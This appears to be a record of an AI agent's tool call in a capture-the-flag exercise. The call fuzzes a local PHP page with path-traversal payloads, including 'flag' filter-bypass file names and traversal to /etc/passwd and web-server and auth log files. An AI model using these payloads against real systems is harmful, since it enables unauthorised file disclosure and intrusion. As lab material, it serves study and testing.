# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":12,"regexp-match":"Post not found|FLAG\\{|root:|\\w{8,}","url":"http://127.0.0.1:32875/post.php?id={{params(path)}}","variables":{"path":["fflaglag.php","../../fflaglag.php","fFLAGlag.php","../../fFLAGlag.php","fflagflaglag.php","../../fflagflaglag.php","../../../..​/var/log/apache2/access.log","../../../../etc/hostname","../../../../etc/passwd","../../../..​/var/log/nginx/access.log","../../../..​/var/log/apache2/error.log","../../../..​/var/log/auth.log"]}},"identifier":"flag_rebuild_and_root_var_probe"}
```

